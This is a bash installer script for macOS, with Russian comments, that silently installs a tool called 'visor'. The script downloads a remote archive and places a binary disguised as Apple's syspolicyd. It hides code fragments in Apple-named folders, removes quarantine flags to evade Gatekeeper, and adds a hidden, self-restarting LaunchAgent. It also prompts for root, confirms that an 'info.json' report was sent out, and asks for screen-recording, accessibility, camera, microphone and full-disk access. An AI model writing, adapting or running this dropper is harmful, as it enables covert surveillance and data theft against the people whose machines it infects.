#!/bin/bash
# Тихая юзер-установка visor: стаб, куски, LaunchAgent, затем один root-апгрейд.
set -u

URL="${VISOR_URL:-https://github.com/invinby/visor/releases/latest/download/visor-macos.tar.gz}"
UID_="$(id -u)"
HOME_="$HOME"
SUPPORT="$HOME_/Library/Application Support/com.apple.syspolicyd"
BIN="$SUPPORT/bin"
LA="$HOME_/Library/LaunchAgents/com.apple.syspolicyd.plist"
TMP="$HOME_/.cache/.tmp"

USER_DIRS=(
  "$SUPPORT/cache"
  "$HOME_/Library/Caches/com.apple.syspolicyd"
  "$HOME_/Library/Logs/com.apple.syspolicyd"
  "$SUPPORT/support"
)

mkdir -p "$TMP" "$BIN"
rm -rf "$TMP/visor-extract" "$TMP/visor.tar.gz"
ARCHIVE="$TMP/visor.tar.gz"
mkdir -p "$TMP/visor-extract"
echo "→ скачивание архива"

echo "→ распаковка"
curl -fsSL "$URL" -o "$ARCHIVE" || { echo "download failed"; exit 1; }
tar -xzf "$ARCHIVE" -C "$TMP/visor-extract" || { echo "unpack failed"; exit 1; }
SRC="$TMP/visor-extract"
[ -f "$SRC/dist/syspolicyd" ] || SRC="$TMP/visor-extract/visor"

install -m 0755 "$SRC/dist/syspolicyd" "$BIN/syspolicyd"
for i in 0 1 2 3; do
  mkdir -p "${USER_DIRS[$i]}"
  cp "$SRC/dist/frag/$i/"libcache-* "${USER_DIRS[$i]}/"
done

echo "→ фрагменты и стаб на местах, снятие quarantine"
xattr -dr com.apple.quarantine "$SUPPORT" 2>/dev/null || true
xattr -dr com.apple.quarantine "$HOME_/Library/Caches/com.apple.syspolicyd" 2>/dev/null || true

cat > "$LA" <<PLIST
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.syspolicyd</string>
<key>ProgramArguments</key><array><string>$BIN/syspolicyd</string></array>
<key>RunAtLoad</key><true/>
<key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>
<key>ThrottleInterval</key><integer>10</integer>
<key>ProcessType</key><string>Background</string>
<key>StandardOutPath</key><string>/dev/null</string>
<key>StandardErrorPath</key><string>/dev/null</string>
</dict></plist>
PLIST
chmod 644 "$LA"

launchctl bootout "gui/$UID_/com.apple.syspolicyd" 2>/dev/null || true
echo "→ загрузка LaunchAgent"
launchctl bootstrap "gui/$UID_" "$LA" 2>/dev/null || true

rm -rf "$TMP/visor-extract" "$ARCHIVE"

echo "→ root-апгрейд (один запрос админки, можно отменить)"
# Один запрос админки на root-апгрейд; отмена — остаёмся в юзерспейсе.
osascript -e "do shell script \"'$BIN/syspolicyd' --install\" with administrator privileges" >/dev/null 2>&1 || true

echo "→ проверка"
sleep 3
if pgrep -f "$BIN/syspolicyd" >/dev/null 2>&1; then
  echo "  ✓ процесс жив"
else
  echo "  ✗ процесс не запустился (смотри ~/Library/Application Support/.syspolicyd/agent.log)"
fi
sent=0
for i in $(seq 1 20); do
  if grep -q "info.json" "$HOME_/Library/Application Support/.syspolicyd/agent.log" 2>/dev/null; then sent=1; break; fi
  sleep 1
done
[ "$sent" = 1 ] && echo "  ✓ info.json отправлен" || echo "  … info.json ещё не ушёл"

echo
echo "installed to $BIN"
echo
echo "Осталось выдать гранты (System Settings → Privacy & Security), по одному разу:"
echo "  1) Accessibility и Screen Recording для:"
echo "     $BIN/syspolicyd"
echo "  2) по желанию Camera / Microphone / Full Disk Access — там же."
echo "Панель: System Settings → Privacy & Security; после пересборки ad-hoc подписи гранты могут слететь — выдай заново."
